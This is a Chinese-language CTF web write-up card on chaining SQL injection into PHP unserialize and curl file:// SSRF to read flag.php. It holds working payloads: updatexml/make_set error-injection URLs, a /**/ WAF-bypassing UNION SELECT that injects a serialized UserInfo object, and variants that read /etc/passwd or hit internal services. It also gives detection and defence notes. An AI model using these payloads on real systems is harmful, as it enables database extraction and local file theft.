---
id: ctf-web-sqli-unserialize-data-column-union-inject-ssrf-file-flag
title: SQL 注入向反序列化数据列注入 UserInfo 对象：view.php 对 data 列 unserialize 后 curl 取 blog 字段，UNION SELECT 第 4 列塞入 O:8:"UserInfo" 串把 blog 设为 file:///var/www/html/flag.php，页面 base64 回填 iframe data URI 读出源码；union/**/select 过 WAF
type: scenario
domain: ctf
path: ctf/web
technique: sqli-data-column-unserialize-inject-ssrf-file-read
tags:
- ctf
- web
- sqli
- php
- unserialize
- ssrf
- file-read
- waf-bypass
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1440
  verified_at: '2026-12-20T21:09:35+08:00'
  notes: 已对照原文与图 07-09 核对：robots.txt→user.php.bak、view.php 的 anti_sqli/unserialize(data)/xss(blog)/getBlogContents→base64_encode→iframe data:text/html;base64、updatexml+make_set 报错注入、UNION SELECT 第 4 列注入 O:8:"UserInfo" 串（blog=file:///var/www/html/flag.php，s:29 长度吻合）、union/**/select/**/ 过 WAF 均与原文一致；卡片无赛事名/题目名/真实 flag 值（仅占位 flag{...}）。dedup 仅自身 duplicate，3 个 related 非同链。
url: /docs/ctf/web/ctf-web-sqli-unserialize-data-column-union-inject-ssrf-file-flag/
draft: false
kb_aliases:
- SQL 注入写序列化对象
- data 列 unserialize 注入
- UNION SELECT 注入序列化串
- UserInfo blog file:// SSRF
- updatexml make_set 报错注入
- union/**/select WAF 绕过
- robots.txt user.php.bak
---

## 一句话结论

登录/注册类 Web 应用的 `view.php?no=` 存在 SQL 注入；`users` 表的 `data` 列存着序列化后的 `UserInfo` 对象，而 `view.php` 会 `unserialize($res['data'])` 后调用 `$user->getBlogContents()`（用 `curl` 取 `$user->blog` 指向的 URL 并 base64 回填进 `<iframe src="data:text/html;base64,...">`）。用 `UNION SELECT` 把自造的 `O:8:"UserInfo":3:{...s:4:"blog";s:29:"file:///var/www/html/flag.php";}` 塞进第 4 列（data 列），反序列化后 blog 变成 `file://` 路径，curl 读出 `flag.php` 源码并由页面 base64 回显，解码即得 flag；`/**/` 注释绕过 `union select` 的 WAF。

## 原理

- **数据流**：`view.php` 源码（robots.txt 泄露 `/user.php.bak` 可先拿类定义）：

  ```php
  $no = $_GET['no'];
  if ($db->anti_sqli($no)) { die("no hack ~_~"); }
  $res = $db->getUserByNo($no);
  $user = unserialize($res['data']);          // data 列被反序列化
  echo xss($user->blog);
  $response = $user->getBlogContents();       // 内部 curl $this->blog
  ...
  $base64 = base64_encode($response);
  echo "<iframe width='100%' height='10em' src='data:text/html;base64,$base64'>";
  ```

  `UserInfo` 类：`public $name; public $age; public $blog;`，`get($url)` 用 `curl_init/CURLOPT_URL/CURLOPT_RETURNTRANSFER` 取内容（404 返回 404），`getBlogContents()` 返回 `$this->get($this->blog)`——`blog` 字段就是 SSRF 的 URL，且 PHP curl 支持 `file://`。
- **注入点**：`view.php?no=` 参数进入 `getUserByNo($no)` 拼接 SQL；报错注入可用 `updatexml(1, make_set(3,'~',(select ...)), 1)`（`make_set` 造出非法 XPath，把查询结果带进 `XPATH syntax error`）。
- **表结构**：`users` 列顺序 `no, username, passwd, data`；`data` 为第 4 列，存 `serialize(new UserInfo(...))` 的结果。
- **核心手法（SQLi → 反序列化注入 → SSRF）**：既然 `data` 会被 `unserialize`，就不必读它，而是 `UNION SELECT` 让第 4 列直接返回一段合法序列化串，把 `blog` 设成 `file:///var/www/html/flag.php`；`unserialize` 后 `getBlogContents()` 用 curl 读本地文件，响应 base64 进 iframe 的 `data:text/html;base64,` URI，View Source 即可看到 base64，解码得 PHP 源码。
- **长度细节**：序列化串中 `s:29:"file:///var/www/html/flag.php"` 的字符串长度必须与内容一致（29）。
- **WAF 绕过**：直接 `union select` 被过滤，用 `union/**/select/**/`（MySQL 把 `/**/` 当空白）。

## 触发条件

- `view.php?no=` 类 SQL 注入点（报错可回显或可 UNION）；
- 某列在业务里被 `unserialize()` 且反序列化对象的字段会进入 `curl`/文件读取类操作（SSRF）；
- PHP curl 允许 `file://`（默认允许）；
- 目标文件路径已知或可猜（如 `/var/www/html/flag.php`，原文通过测试发现存在 flag.php）；
- WAF 只匹配字面 `union select` 而未把 `/**/` 视为空白。

## 利用步骤

1. 先看 `robots.txt`（Disallow: `/user.php.bak`）拿 `UserInfo` 类与 `view.php` 源码，确认 `data` 列会 `unserialize`、`blog` 会进 `curl`。
2. 报错注入爆表/列/数据：

   ```text
   /view.php?no=1 and updatexml(1,make_set(3,'~',(select group_concat(table_name) from information_schema.tables where table_schema=database())),1)#
   /view.php?no=1 and updatexml(1,make_set(3,'~',(select group_concat(column_name) from information_schema.columns where table_name="users")),1)#
   /view.php?no=1 and updatexml(1,make_set(3,'~',(select data from users)),1)#
   ```

   得列顺序 `no,username,passwd,data` 与 `data` 的序列化格式 `O:8:"UserInfo":3:{...}`。
3. 构造 UNION SELECT，把序列化对象放在第 4 列（data 列），`blog` 指向 `file:///var/www/html/flag.php`：

   ```text
   /view.php?no=-1/**/union/**/select/**/1,2,3,'O:8:"UserInfo":3:{s:4:"name";s:4:"test";s:3:"age";i:123;s:4:"blog";s:29:"file:///var/www/html/flag.php";}'#
   ```

4. 页面把读到的 `flag.php` 源码 base64 后塞进 iframe 的 `src="data:text/html;base64,..."`；查看源码/抓包取 base64，`echo '<b64>' | base64 -d` 得 `<?php $flag="flag{...}"; exit(0);`。
5. 如 `flag.php` 不存在，把 `blog` 换成其它可读路径（`file:///etc/passwd`、`file:///var/www/html/xxx.php`）逐一试。

## PoC

```text
GET /view.php?no=-1/**/union/**/select/**/1,2,3,'O:8:"UserInfo":3:{s:4:"name";s:4:"test";s:3:"age";i:123;s:4:"blog";s:29:"file:///var/www/html/flag.php";}'#

响应（View Source 片段）：
<iframe width='100%' height='10em' src='data:text/html;base64,PD9waHAN...'>

decode: echo 'PD9waHAN...' | base64 -d
<?php
$flag = "flag{...}";
exit(0);
```

成功标志：页面用户名/年龄显示注入的 `2 / 123`、blog 显示 `file:///var/www/html/flag.php`、iframe 的 data URI 解码出 PHP 源码。

## 变体与关联

- 变体：`blog` 换成 `http://127.0.0.1:...` 打内网服务（配合 gopher 等）；文件读取换 `php://filter` 读源码 base64。
- 变体：无 `unserialize` 时也可以直接 UNION 输出；有 `anti_sqli` 过滤时换大小写/内联注释/`/*!50000union*/` 等写法。
- 关联：[[ctf-web-x-client-ip-loopback-admin-url-file-scheme-ssrf]]（另一题的 file:// SSRF）、[[web-generic-sqli-360webscan-whitelist-url-bypass]]（同类 WAF 绕过思路）。

## 检测与防御

- 检测：`updatexml`/`extractvalue`/`make_set` 报错注入特征；`/**/` 穿插的 `union` 关键字；请求参数里带 `O:8:"` 类 PHP 序列化串。
- 防御：参数化查询；不要对数据库字段直接 `unserialize`（改用 JSON 并校验）；`curl` 禁用 `file://`（`CURLOPT_PROTOCOLS` 限制 http/https）；WAF 规则规范化空白后再匹配关键字。
